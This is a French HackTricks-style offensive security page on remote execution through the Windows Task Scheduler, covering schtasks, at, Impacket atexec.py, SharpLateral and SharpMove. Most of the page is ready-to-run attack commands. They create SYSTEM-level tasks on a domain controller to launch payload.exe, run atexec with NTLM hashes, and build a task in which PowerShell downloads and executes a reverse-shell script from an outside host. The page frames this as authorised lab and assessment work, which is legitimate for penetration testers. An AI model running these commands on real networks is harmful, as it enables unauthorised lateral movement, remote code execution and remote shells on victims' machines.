# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Fonctionnement

Avec un accès administratif à un hôte Windows, un opérateur peut créer et démarrer une tâche planifiée à distance. L’option `/S` sélectionne l’hôte distant, `/U` et `/P` fournissent les identifiants nécessaires à la création de la tâche, et `/RU` sélectionne le compte sous lequel la tâche s’exécute. La commande indiquée par `/TR` doit exister sur le système distant.<sup>[[1]](#references)</sup>

L’ancienne commande `at` peut également planifier une commande sur un hôte distant lorsque le service Planificateur de tâches est en cours d’exécution. Elle exécute les tâches planifiées sous le compte de service, qui est généralement `SYSTEM` :<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Créez la tâche, puis démarrez-la :

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Par exemple :

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Pour une tâche hebdomadaire récurrente, utilisez une planification hebdomadaire valide et indiquez explicitement le jour :

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Une action de tâche peut également appeler PowerShell directement. L’exemple de laboratoire suivant télécharge et exécute un script ; hébergez la charge utile uniquement sur une infrastructure autorisée pour l’évaluation :

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` d’Impacket automatise l’exécution de commandes à distance via le service Planificateur de tâches et prend en charge l’authentification par mot de passe, hachage NTLM ou Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` par l’intermédiaire de SMB

Exécuter des commandes via le Planificateur de tâches (en utilisant _\pipe\atsvc_ via SMB).\
Sous **Kali** , le script se trouve dans /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral et SharpMove

SharpLateral propose une méthode d’exécution par tâche planifiée :<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove propose une autre implémentation du Planificateur de tâches :<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Pour en savoir plus sur [**l’utilisation de schtasks avec des tickets d’argent**](../active-directory-methodology/silver-ticket.md#host).

Supprimez les tâches de test après utilisation :

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Microsoft Learn - création de schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - commande `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
